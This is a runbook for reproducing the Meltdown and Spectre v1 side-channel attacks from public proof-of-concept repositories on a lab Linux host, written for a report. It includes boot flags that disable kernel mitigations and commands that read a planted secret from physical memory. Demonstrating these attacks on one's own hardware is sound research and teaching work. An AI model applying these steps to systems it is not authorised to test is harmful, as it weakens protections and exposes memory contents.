# Proof-of-concept runbook

The scripts in `../setup/` clone the two repositories into this folder and build them.
This file explains how to **run** each PoC and capture output for the report.

> All of this must run on an **x86-64 Linux** host or VM with mitigations disabled.
> The repos use `rdtsc`/`rdtscp` cycle timing and `clflush`; they are x86-only.

## 0. Disable mitigations (so the attacks can actually leak)
Add kernel boot flags, then reboot:
```
# /etc/default/grub -> GRUB_CMDLINE_LINUX_DEFAULT
mitigations=off nopti nospectre_v1 nospectre_v2 spec_store_bypass_disable=off
sudo update-grub && sudo reboot
```
After reboot, confirm with `../setup/00_check_system.sh` — the vulnerabilities files
should say "Vulnerable", and `../setup/01_run_checker.sh` should show the relevant
CVEs as **KO** (vulnerable).

## 1. Meltdown — `IAIK/meltdown`
```
cd meltdown
./test                       # sanity: "If you can read this, auto-config works"
sudo ./kaslr_offset          # find the kernel physical-map offset (statistical)
# more reliable if available:
sudo insmod kaslr_offset/kaslr_offset.ko 2>/dev/null; dmesg | tail
sudo ./reliability 0xffff...  # success rate at that offset
sudo ./secret                # writes a known secret to a physical address, prints the address
sudo ./physical_reader <addr>  # Meltdown-reads that physical address
```
Capture each with `tee`, e.g. `sudo ./reliability 0xffff... | tee ../../logs/meltdown_reliability.txt`.
Take screenshots of `reliability`, `secret`+`physical_reader`, and (optionally) `memdump`
into `../screenshots/`.

**Expected on a patched/modern CPU:** `physical_reader` fails to recover the secret.
On post-2018 Intel and on Apple Silicon, Meltdown (CVE-2017-5754) is fixed in silicon,
so a negative result here is the correct result — document it, don't fight it.

## 2. Spectre v1 — `flxwu/spectre-attack-demo`
```
cd spectre-attack-demo
./spectre          # prints the recovered "secret" string, byte by byte, with a
                   # confidence score per character (Spectre v1 / bounds-check bypass)
```
Capture with `./spectre | tee ../../logs/spectre_run.txt` and screenshot into `../screenshots/`.

Spectre v1 has **no microcode fix** — it is mitigated per-site in software (e.g. `lfence`,
array index masking). A generic `-O0` build with mitigations off will usually leak on
most CPUs, including ones where Meltdown fails.

## 3. ARM fallback (only if no x86 machine is available)
Apple Silicon / ARM cannot run the repos above. For a Spectre-v1 demonstration on ARM64,
a self-contained single-file PoC compiles with:
```
gcc -O0 -o spectre_v1_arm spectre_v1_arm.c   # uses a timing gadget + __builtin___clear_cache
```
Place such a file here and document in the report that Meltdown is **not reproducible**
on this hardware (ARM is not affected by CVE-2017-5754 in the same way), which is itself
a valid architectural finding. Prefer a real x86 machine if you can borrow one.
